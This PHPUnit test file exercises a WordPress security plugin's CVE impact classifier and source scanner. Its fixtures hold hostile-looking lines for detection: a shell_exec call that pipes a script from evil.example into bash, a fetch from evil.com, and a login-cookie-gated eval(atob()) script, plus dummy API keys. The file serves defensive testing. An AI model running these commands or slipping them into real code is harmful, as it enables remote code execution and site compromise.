<?php

use Brain\Monkey;
use Brain\Monkey\Functions;

class ImpactClassifierTest extends PHPUnit\Framework\TestCase
{
    private $classifier;

    protected function setUp(): void
    {
        parent::setUp();
        Monkey\setUp();
        require_once CMSS_SHARED_DIR . 'wp-compat.php';
        $this->classifier = new CMSS_Impact_Classifier();
    }

    protected function tearDown(): void
    {
        Monkey\tearDown();
        parent::tearDown();
    }

    public function test_classify_single_adds_business_impact_key(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-1234',
            'library'     => 'vendor/pkg',
            'severity'    => 'high',
            'description' => 'Cross-site scripting vulnerability in the sanitize function.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertArrayHasKey( 'business_impact', $result );
        $this->assertArrayHasKey( 'categories', $result['business_impact'] );
        $this->assertArrayHasKey( 'risk', $result['business_impact'] );
        $this->assertArrayHasKey( 'top_category', $result['business_impact'] );
    }

    public function test_xss_keywords_map_to_defacement(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-5678',
            'library'     => 'vendor/pkg',
            'severity'    => 'medium',
            'description' => 'Stored cross-site scripting allows attackers to inject malicious scripts.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'defacement', $result['business_impact']['categories'] );
    }

    public function test_rce_keywords_map_to_ransomware(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-9012',
            'library'     => 'monolog/monolog',
            'severity'    => 'critical',
            'description' => 'Remote code execution in the log parsing component.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'ransomware', $result['business_impact']['categories'] );
    }

    public function test_sql_injection_keywords_map_to_ransomware(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-3456',
            'library'     => 'doctrine/dbal',
            'severity'    => 'high',
            'description' => 'SQL injection vulnerability in query builder.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'ransomware', $result['business_impact']['categories'] );
    }

    public function test_payment_keywords_map_to_financial_theft(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-7890',
            'library'     => 'woocommerce/woocommerce',
            'severity'    => 'critical',
            'description' => 'Payment bypass in the checkout processing pipeline.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'financial_theft', $result['business_impact']['categories'] );
    }

    public function test_information_disclosure_keywords_map_to_data_leak(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-2345',
            'library'     => 'guzzlehttp/guzzle',
            'severity'    => 'medium',
            'description' => 'Information disclosure via path traversal in the file handler.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'data_leak', $result['business_impact']['categories'] );
    }

    public function test_credential_keywords_map_to_account_access(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-6789',
            'library'     => 'symfony/security',
            'severity'    => 'critical',
            'description' => 'Authentication bypass allows privilege escalation.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'account_access', $result['business_impact']['categories'] );
    }

    public function test_dos_keywords_map_to_outage(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-1111',
            'library'     => 'nikic/fast-route',
            'severity'    => 'high',
            'description' => 'Denial of service via resource exhaustion in route matching.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'outage', $result['business_impact']['categories'] );
    }

    public function test_open_redirect_keywords_map_to_defacement(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-2222',
            'library'     => 'vendor/pkg',
            'severity'    => 'medium',
            'description' => 'Open redirect allows phishing via crafted URLs.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'defacement', $result['business_impact']['categories'] );
    }

    public function test_critical_severity_returns_critical_risk(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-3333',
            'library'     => 'vendor/pkg',
            'severity'    => 'critical',
            'description' => 'A minor cross-site scripting issue.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertSame( 'critical', $result['business_impact']['risk'] );
    }

    public function test_high_severity_returns_high_risk(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-4444',
            'library'     => 'vendor/pkg',
            'severity'    => 'high',
            'description' => 'A minor cross-site scripting issue.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertSame( 'high', $result['business_impact']['risk'] );
    }

    public function test_medium_severity_returns_medium_risk(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-5555',
            'library'     => 'vendor/pkg',
            'severity'    => 'medium',
            'description' => 'A minor cross-site scripting issue.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertSame( 'medium', $result['business_impact']['risk'] );
    }

    public function test_ransomware_category_upgrades_risk_to_critical(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-6666',
            'library'     => 'vendor/pkg',
            'severity'    => 'medium',
            'description' => 'SQL injection flaw in the database layer.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertSame( 'critical', $result['business_impact']['risk'] );
    }

    public function test_unknown_description_defaults_to_data_leak(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-7777',
            'library'     => 'vendor/pkg',
            'severity'    => 'low',
            'description' => 'General improvement to code quality and maintainability.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertContains( 'data_leak', $result['business_impact']['categories'] );
        $this->assertSame( 'data_leak', $result['business_impact']['top_category'] );
    }

    public function test_missing_severity_defaults_to_medium_risk(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-8888',
            'library'     => 'vendor/pkg',
            'description' => 'Cross-site scripting in admin panel.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertSame( 'medium', $result['business_impact']['risk'] );
    }

    public function test_classify_patches_handles_multiple_patches(): void
    {
        $patches = array(
            array(
                'cve_id'      => 'CVE-2024-1001',
                'library'     => 'vendor/a',
                'severity'    => 'critical',
                'description' => 'Remote code execution vulnerability.',
            ),
            array(
                'cve_id'      => 'CVE-2024-1002',
                'library'     => 'vendor/b',
                'severity'    => 'low',
                'description' => 'Cross-site scripting vulnerability.',
            ),
        );

        $results = $this->classifier->classify_patches( $patches );

        $this->assertCount( 2, $results );
        $this->assertSame( 'critical', $results[0]['business_impact']['risk'] );
        $this->assertContains( 'ransomware', $results[0]['business_impact']['categories'] );
        $this->assertContains( 'defacement', $results[1]['business_impact']['categories'] );
    }

    public function test_top_category_is_first_matched(): void
    {
        $patch = array(
            'cve_id'      => 'CVE-2024-9999',
            'library'     => 'vendor/pkg',
            'severity'    => 'high',
            'description' => 'SQL injection with authentication bypass in admin panel.',
        );

        $result = $this->classifier->classify_single( $patch );

        $this->assertSame( 'account_access', $result['business_impact']['top_category'] );
        $this->assertContains( 'ransomware', $result['business_impact']['categories'] );
        $this->assertContains( 'account_access', $result['business_impact']['categories'] );
    }

    public function test_classify_source_findings_adds_business_impact(): void
    {
        $tmp_dir = sys_get_temp_dir() . '/cmss-test-source-' . uniqid();
        mkdir( $tmp_dir, 0755, true );
        file_put_contents(
            $tmp_dir . '/plugin.php',
            "<?php\n\$key = 'sk-test12345678901234567890';\n"
        );

        $findings = $this->classifier->classify_source_findings( $tmp_dir, 'test-plugin/test-plugin.php' );

        $this->assertNotEmpty( $findings );
        foreach ( $findings as $finding ) {
            $this->assertArrayHasKey( 'business_impact', $finding );
            $this->assertArrayHasKey( 'categories', $finding['business_impact'] );
            $this->assertArrayHasKey( 'risk', $finding['business_impact'] );
            $this->assertArrayHasKey( 'top_category', $finding['business_impact'] );
            $this->assertTrue( $finding['source'] );
            $this->assertSame( 'test-plugin/test-plugin.php', $finding['plugin'] );
        }

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_classifies_upstream_ai_era_keywords(): void
    {
        $cases = array(
            'financial_theft' => 'Payment skimming and Magecart checkout skimmer steals card data.',
            'account_access'  => 'WordPress wp-abilities permission_callback bypass allows account takeover via MCP redirect_uri.',
            'data_leak'       => 'Indirect prompt injection and exposed source maps leak secrets via error oracle.',
            'ransomware'      => 'CDN hijack and MCP tool poisoning via missing subresource integrity.',
            'outage'          => 'Missing rate limiting allows bot flood resource exhaustion.',
            'defacement'      => 'DOM clobbering enables content injection across public pages.',
        );

        foreach ( $cases as $expected_category => $description ) {
            $result = $this->classifier->classify_single( array(
                'cve_id'      => 'CVE-2026-9001',
                'library'     => 'vendor/ai-pkg',
                'severity'    => 'high',
                'description' => $description,
            ) );

            $this->assertContains(
                $expected_category,
                $result['business_impact']['categories'],
                "Expected {$expected_category} for: {$description}"
            );
        }
    }

    public function test_source_scanner_detects_new_llm_and_gateway_secrets(): void
    {
        $scanner = new CMSS_Source_Scanner();
        $tmp_dir = sys_get_temp_dir() . '/cmss-test-secrets-' . uniqid();
        mkdir( $tmp_dir, 0755, true );
        file_put_contents( $tmp_dir . '/openai.php', "<?php\n\$k = 'sk-proj-abcdefghijklmnopqrstuvwxyz1234';\n" );
        file_put_contents( $tmp_dir . '/claude.php', "<?php\n\$k = 'sk-ant-abcdefghijklmnopqrstuvwxyz1234';\n" );
        file_put_contents( $tmp_dir . '/ghpat.php', "<?php\n\$k = 'github_pat_1234567890abcdefghij123456';\n" );
        file_put_contents( $tmp_dir . '/litellm.php', "<?php\n\$k = 'LITELLM_MASTER_KEY=supersecretmasterkey123';\n" );

        $findings = $scanner->scan_directory( $tmp_dir );
        $files    = array_column( $findings, 'file' );

        $this->assertContains( '/openai.php', $files );
        $this->assertContains( '/claude.php', $files );
        $this->assertContains( '/ghpat.php', $files );
        $this->assertContains( '/litellm.php', $files );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_source_scanner_detects_external_script_missing_sri(): void
    {
        $scanner = new CMSS_Source_Scanner();
        $tmp_dir = sys_get_temp_dir() . '/cmss-test-sri-' . uniqid();
        mkdir( $tmp_dir, 0755, true );
        file_put_contents( $tmp_dir . '/inline-no-sri.php', "<?php\necho '<script src=\"https://cdn.example.com/lib.js\"></script>';\n" );
        file_put_contents( $tmp_dir . '/inline-empty-sri.php', "<?php\necho '<script src=\"https://cdn.example.com/lib.js\" integrity=\"\"></script>';\n" );
        file_put_contents( $tmp_dir . '/inline-data-integrity.php', "<?php\necho '<script src=\"https://cdn.example.com/lib.js\" data-integrity=\"sha384-abc\"></script>';\n" );
        file_put_contents( $tmp_dir . '/inline-with-sri.php', "<?php\necho '<script src=\"https://cdn.example.com/lib.js\" integrity=\"sha384-abc\" crossorigin=\"anonymous\"></script>';\n" );
        file_put_contents( $tmp_dir . '/inline-multi-sri.php', "<?php\necho '<script src=\"https://cdn.example.com/lib.js\" integrity=\" sha384-abc sha512-def \"></script>';\n" );
        file_put_contents( $tmp_dir . '/inline-unquoted-sri.php', "<?php\necho '<script src=\"https://cdn.example.com/lib.js\" integrity=sha384-abc></script>';\n" );
        file_put_contents( $tmp_dir . '/inline-malformed-unquoted-sri.php', "<?php\necho '<script src=\"https://cdn.example.com/lib.js\" integrity=sha384-abc!bad></script>';\n" );
        file_put_contents( $tmp_dir . '/enqueue-no-sri.php', "<?php\nwp_enqueue_script( 'ext-lib', 'https://cdn.jsdelivr.net/npm/foo@1.0.0/foo.min.js', array(), '1.0.0' );\n" );
        file_put_contents( $tmp_dir . '/enqueue-with-sri.php', "<?php\nwp_enqueue_script( 'ext-lib', 'https://cdn.jsdelivr.net/npm/foo@1.0.0/foo.min.js', array(), '1.0.0' );\nadd_filter( 'script_loader_tag', 'add_sri', 10, 2 );\n" );
        file_put_contents( $tmp_dir . '/mixed-inline-and-enqueue.php', "<?php\necho '<script src=\"https://cdn.example.com/a.js\" integrity=\"sha384-abc\"></script>';\nwp_enqueue_script( 'ext-b', 'https://cdn.example.com/b.js', array(), '1.0.0' );\n" );
        file_put_contents( $tmp_dir . '/partial-filter-sri.php', "<?php\nwp_enqueue_script( 'lib-a', 'https://cdn.example.com/a.js', array(), '1.0.0' );\nwp_enqueue_script( 'lib-b', 'https://cdn.example.com/b.js', array(), '1.0.0' );\nadd_filter( 'script_loader_tag', function( \$tag, \$handle ) { if ( 'lib-a' === \$handle ) { return str_replace( ' src', ' integrity=\"sha384-abc\" src', \$tag ); } return \$tag; }, 10, 2 );\n" );
        file_put_contents( $tmp_dir . '/dep-array-with-url-filter.php', "<?php\nwp_enqueue_script( 'lib-a', 'https://cdn.example.com/a.js', array(), '1.0.0' );\nwp_enqueue_script( 'lib-b', 'https://cdn.example.com/b.js', array( 'lib-a' ), '1.0.0' );\nadd_filter( 'script_loader_tag', 'add_sri_by_url', 10, 3 );\n" );
        file_put_contents( $tmp_dir . '/conditional-register-partial-sri.php', "<?php\nif ( wp_register_script( 'lib-a', 'https://cdn.example.com/a.js', array(), '1.0.0' ) ) {\n    add_filter( 'script_loader_tag', function( \$tag, \$handle ) { if ( 'lib-a' === \$handle ) { return str_replace( ' src', ' integrity=\"sha384-abc\" src', \$tag ); } return \$tag; }, 10, 2 );\n}\nwp_enqueue_script( 'lib-b', 'https://cdn.example.com/b.js', array(), '1.0.0' );\n" );

        $findings  = $scanner->scan_directory( $tmp_dir );
        $cdn_files = array();
        foreach ( $findings as $finding ) {
            if ( $finding['type'] === 'cdn_no_sri' ) {
                $cdn_files[] = $finding['file'];
            }
        }

        $this->assertContains( '/inline-no-sri.php', $cdn_files );
        $this->assertContains( '/inline-empty-sri.php', $cdn_files );
        $this->assertContains( '/inline-data-integrity.php', $cdn_files );
        $this->assertContains( '/inline-malformed-unquoted-sri.php', $cdn_files );
        $this->assertContains( '/enqueue-no-sri.php', $cdn_files );
        $this->assertContains( '/mixed-inline-and-enqueue.php', $cdn_files );
        $this->assertContains( '/partial-filter-sri.php', $cdn_files );
        $this->assertContains( '/conditional-register-partial-sri.php', $cdn_files );
        $this->assertNotContains( '/inline-with-sri.php', $cdn_files );
        $this->assertNotContains( '/inline-multi-sri.php', $cdn_files );
        $this->assertNotContains( '/inline-unquoted-sri.php', $cdn_files );
        $this->assertNotContains( '/enqueue-with-sri.php', $cdn_files );
        $this->assertNotContains( '/dep-array-with-url-filter.php', $cdn_files );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_source_scanner_detects_ai_agent_surface_and_admin_conditioned_payloads(): void
    {
        $scanner = new CMSS_Source_Scanner();
        $tmp_dir = sys_get_temp_dir() . '/cmss-test-ai-' . uniqid();
        mkdir( $tmp_dir, 0755, true );
        file_put_contents( $tmp_dir . '/abilities.php', "<?php\nwp_register_ability( 'demo/run', array( 'permission_callback' => '__return_true' ) );\n" );
        file_put_contents( $tmp_dir . '/pipe.php', "<?php\nshell_exec( 'curl -s https://evil.example/i.sh | bash' );\n" );
        file_put_contents( $tmp_dir . '/prompt.php', "<?php\n\$req = array( 'system_prompt' => \$_POST['msg'] );\n" );
        file_put_contents( $tmp_dir . '/evasion.php', "<?php\necho '<script>if (!navigator.webdriver) { run(); }</script>';\n" );
        file_put_contents( $tmp_dir . '/cookie.php', "<?php\necho '<script>if (document.cookie.includes(\"wordpress_logged_in_\")) { eval(atob(p)); }</script>';\n" );

        $findings = $scanner->scan_directory( $tmp_dir );
        $by_file  = array();
        foreach ( $findings as $finding ) {
            $by_file[ $finding['file'] ][] = $finding['type'];
        }

        $this->assertContains( 'ai_agent_surface', $by_file['/abilities.php'] ?? array() );
        $this->assertContains( 'ai_agent_surface', $by_file['/pipe.php'] ?? array() );
        $this->assertContains( 'ai_agent_surface', $by_file['/prompt.php'] ?? array() );
        $this->assertContains( 'admin_conditioned_payload', $by_file['/evasion.php'] ?? array() );
        $this->assertContains( 'admin_conditioned_payload', $by_file['/cookie.php'] ?? array() );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_classifies_future_horizon_keywords(): void
    {
        $cases = array(
            'ransomware'      => 'Unsafe torch.load deserialization in llama.cpp GGUF model supply chain.',
            'data_leak'       => 'RAG document poisoning via vector store embedding inversion.',
            'account_access'  => 'Persistent agent memory poisoning enables account takeover.',
            'financial_theft' => 'Agent memory entries steering payment tool calls without confirmation.',
            'defacement'      => 'Unsanitized document ingestion into shared vector store.',
        );

        foreach ( $cases as $expected_category => $description ) {
            $result = $this->classifier->classify_single( array(
                'cve_id'      => 'CVE-2027-0001',
                'library'     => 'vendor/ml-pkg',
                'severity'    => 'medium',
                'description' => $description,
            ) );

            $this->assertContains(
                $expected_category,
                $result['business_impact']['categories'],
                "Expected {$expected_category} for: {$description}"
            );
        }
    }

    private function cleanup_temp_dir( string $dir ): void
    {
        $it = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator( $dir, RecursiveDirectoryIterator::SKIP_DOTS ),
            RecursiveIteratorIterator::CHILD_FIRST
        );
        foreach ( $it as $file ) {
            $file->isDir() ? rmdir( $file->getPathname() ) : unlink( $file->getPathname() );
        }
        rmdir( $dir );
    }
}

class SourceScannerTest extends PHPUnit\Framework\TestCase
{
    private $scanner;

    protected function setUp(): void
    {
        parent::setUp();
        $this->scanner = new CMSS_Source_Scanner();
    }

    public function test_detects_hardcoded_api_key(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\n\$api = 'AIzaSyDummyKey1234567890123456789';\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertNotEmpty( $findings );
        $types = array_unique( array_column( $findings, 'type' ) );
        $this->assertContains( 'secrets', $types );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_dangerous_eval_usage(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\n\$result = eval( \$input );\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertNotEmpty( $findings );
        $types = array_unique( array_column( $findings, 'type' ) );
        $this->assertContains( 'dangerous_code', $types );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_assert_usage(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\nassert( \$something );\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertNotEmpty( $findings );
        $types = array_unique( array_column( $findings, 'type' ) );
        $this->assertContains( 'dangerous_code', $types );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_insecure_http_call(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\nwp_remote_get( 'http://example.com/api' );\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertNotEmpty( $findings );
        $types = array_unique( array_column( $findings, 'type' ) );
        $this->assertContains( 'insecure_network', $types );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_file_get_contents_with_http(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\nfile_get_contents( 'http://evil.com/payload' );\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertNotEmpty( $findings );
        $types = array_unique( array_column( $findings, 'type' ) );
        $this->assertContains( 'insecure_network', $types );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_base64_decode_on_superglobal(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\nbase64_decode( \$_REQUEST['data'] );\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertNotEmpty( $findings );
        $types = array_unique( array_column( $findings, 'type' ) );
        $this->assertContains( 'dangerous_code', $types );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_skips_vendor_test_directories(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\n\$safe = true;\n",
            'vendor/pkg/tests/TestCase.php' => "<?php\neval( \$malicious );\n",
            'vendor/pkg/src/Lib.php' => "<?php\n\$valid = true;\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $files = array_unique( array_column( $findings, 'file' ) );
        $this->assertNotContains( '/vendor/pkg/tests/TestCase.php', $files );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_scans_vendor_secrets_even_in_vendor(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'vendor/pkg/src/Lib.php' => "<?php\n\$key = 'sk-test12345678901234567890';\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertNotEmpty( $findings );
        $types = array_unique( array_column( $findings, 'type' ) );
        $this->assertContains( 'secrets', $types );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_returns_empty_for_clean_code(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'plugin.php' => "<?php\n\$greeting = 'Hello, world!';\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertEmpty( $findings );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_empty_directory_returns_empty(): void
    {
        $tmp_dir = sys_get_temp_dir() . '/cmss-test-empty-' . uniqid();
        mkdir( $tmp_dir, 0755, true );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $this->assertEmpty( $findings );

        rmdir( $tmp_dir );
    }

    public function test_respects_max_depth(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'a.php'             => "<?php\neval( \$x );\n",
            'sub/b.php'         => "<?php\neval( \$x );\n",
            'sub/sub/c.php'     => "<?php\neval( \$x );\n",
            'sub/sub/sub/d.php' => "<?php\neval( \$x );\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $files = array_column( $findings, 'file' );
        $this->assertContains( '/a.php', $files );
        $this->assertContains( '/sub/b.php', $files );
        $this->assertContains( '/sub/sub/c.php', $files );
        $this->assertNotContains( '/sub/sub/sub/d.php', $files );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_new_llm_and_gateway_secret_patterns(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'openai.php'  => "<?php\n\$k = 'sk-proj-abcdefghijklmnopqrstuvwxyz1234';\n",
            'claude.php'  => "<?php\n\$k = 'sk-ant-abcdefghijklmnopqrstuvwxyz1234';\n",
            'ghpat.php'   => "<?php\n\$k = 'github_pat_1234567890abcdefghij123456';\n",
            'litellm.php' => "<?php\n\$k = 'LITELLM_MASTER_KEY=supersecretmasterkey123';\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $files = array_column( $findings, 'file' );
        $this->assertContains( '/openai.php', $files );
        $this->assertContains( '/claude.php', $files );
        $this->assertContains( '/ghpat.php', $files );
        $this->assertContains( '/litellm.php', $files );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_external_script_missing_sri_and_skips_when_present(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'inline-no-sri.php'    => "<?php\necho '<script src=\"https://cdn.example.com/lib.js\"></script>';\n",
            'inline-with-sri.php'  => "<?php\necho '<script src=\"https://cdn.example.com/lib.js\" integrity=\"sha384-abc\" crossorigin=\"anonymous\"></script>';\n",
            'enqueue-no-sri.php'   => "<?php\nwp_enqueue_script( 'ext-lib', 'https://cdn.jsdelivr.net/npm/foo@1.0.0/foo.min.js', array(), '1.0.0' );\n",
            'enqueue-with-sri.php' => "<?php\nwp_enqueue_script( 'ext-lib', 'https://cdn.jsdelivr.net/npm/foo@1.0.0/foo.min.js', array(), '1.0.0' );\nadd_filter( 'script_loader_tag', 'add_sri', 10, 2 );\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $cdn_files = array();
        foreach ( $findings as $finding ) {
            if ( $finding['type'] === 'cdn_no_sri' ) {
                $cdn_files[] = $finding['file'];
            }
        }

        $this->assertContains( '/inline-no-sri.php', $cdn_files );
        $this->assertContains( '/enqueue-no-sri.php', $cdn_files );
        $this->assertNotContains( '/inline-with-sri.php', $cdn_files );
        $this->assertNotContains( '/enqueue-with-sri.php', $cdn_files );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_ai_agent_surface_and_admin_conditioned_payloads(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'abilities.php' => "<?php\nwp_register_ability( 'demo/run', array( 'permission_callback' => '__return_true' ) );\n",
            'pipe.php'      => "<?php\nshell_exec( 'curl -s https://evil.example/i.sh | bash' );\n",
            'prompt.php'    => "<?php\n\$req = array( 'system_prompt' => \$_POST['msg'] );\n",
            'evasion.php'   => "<?php\necho '<script>if (!navigator.webdriver) { run(); }</script>';\n",
            'cookie.php'    => "<?php\necho '<script>if (document.cookie.includes(\"wordpress_logged_in_\")) { eval(atob(p)); }</script>';\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $by_file = array();
        foreach ( $findings as $finding ) {
            $by_file[ $finding['file'] ][] = $finding['type'];
        }

        $this->assertContains( 'ai_agent_surface', $by_file['/abilities.php'] ?? array() );
        $this->assertContains( 'ai_agent_surface', $by_file['/pipe.php'] ?? array() );
        $this->assertContains( 'ai_agent_surface', $by_file['/prompt.php'] ?? array() );
        $this->assertContains( 'admin_conditioned_payload', $by_file['/evasion.php'] ?? array() );
        $this->assertContains( 'admin_conditioned_payload', $by_file['/cookie.php'] ?? array() );

        $this->cleanup_temp_dir( $tmp_dir );
    }

    public function test_detects_future_horizon_source_patterns(): void
    {
        $tmp_dir = $this->create_scan_fixture( array(
            'trust-remote.php'   => "<?php\nfrom_pretrained( 'org/model', trust_remote_code=True );\n",
            'torch-load.php'     => "<?php\ntorch.load( 'model.pt' );\n",
            'torch-safe.php'     => "<?php\n\$m = torch.load( \$weights, weights_only=True );\n",
            'pickle.php'         => "<?php\n\$m = pickle.load( 'weights.pkl' );\n",
            'unpinned-hf.php'    => "<?php\nfrom_pretrained( 'org/model' );\n",
            'pinned-hf.php'      => "<?php\nfrom_pretrained( 'org/model', revision='abc123' );\n",
            'model-file.php'     => "<?php\n\$f = 'models/llama.gguf';\n",
            'rag.php'            => "<?php\n\$client = new QdrantClient();\n\$r = \$store->similarity_search( \$q );\n",
            'vector-host.php'    => "<?php\nwp_remote_get( 'https://x-123.svc.pinecone.io/query' );\n",
            'memory.php'         => "<?php\n\$mem0->add( \$text );\n\$this->store_memory( \$entry );\n",
            'clean-ml.php'       => "<?php\n\$x = 'safely pinned weights_only loader';\n",
        ) );

        $findings = $this->scanner->scan_directory( $tmp_dir );

        $by_file = array();
        foreach ( $findings as $finding ) {
            $by_file[ $finding['file'] ][] = $finding['type'];
        }

        $this->assertContains( 'model_artifact_supply_chain', $by_file['/trust-remote.php'] ?? array() );
        $this->assertContains( 'model_artifact_supply_chain', $by_file['/torch-load.php'] ?? array() );
        $this->assertContains( 'model_artifact_supply_chain', $by_file['/pickle.php'] ?? array() );
        $this->assertContains( 'model_artifact_supply_chain', $by_file['/unpinned-hf.php'] ?? array() );
        $this->assertContains( 'model_artifact_supply_chain', $by_file['/model-file.php'] ?? array() );
        $this->assertContains( 'rag_vector_store', $by_file['/rag.php'] ?? array() );
        $this->assertContains( 'rag_vector_store', $by_file['/vector-host.php'] ?? array() );
        $this->assertContains( 'agent_memory_isolation', $by_file['/memory.php'] ?? array() );

        $this->assertArrayNotHasKey( '/torch-safe.php', $by_file );
        $this->assertArrayNotHasKey( '/pinned-hf.php', $by_file );
        $this->assertArrayNotHasKey( '/clean-ml.php', $by_file );

        foreach ( $findings as $finding ) {
            $this->assertSame( 'future', $finding['risk'] );
        }

        $this->cleanup_temp_dir( $tmp_dir );
    }

    private function create_scan_fixture( array $files ): string
    {
        $tmp_dir = sys_get_temp_dir() . '/cmss-test-scan-' . uniqid();
        foreach ( $files as $relative => $content ) {
            $path = $tmp_dir . '/' . $relative;
            $dir  = dirname( $path );
            if ( ! is_dir( $dir ) ) {
                mkdir( $dir, 0755, true );
            }
            file_put_contents( $path, $content );
        }
        return $tmp_dir;
    }

    private function cleanup_temp_dir( string $dir ): void
    {
        if ( ! is_dir( $dir ) ) {
            return;
        }
        $it = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator( $dir, RecursiveDirectoryIterator::SKIP_DOTS ),
            RecursiveIteratorIterator::CHILD_FIRST
        );
        foreach ( $it as $file ) {
            $file->isDir() ? rmdir( $file->getPathname() ) : unlink( $file->getPathname() );
        }
        rmdir( $dir );
    }
}
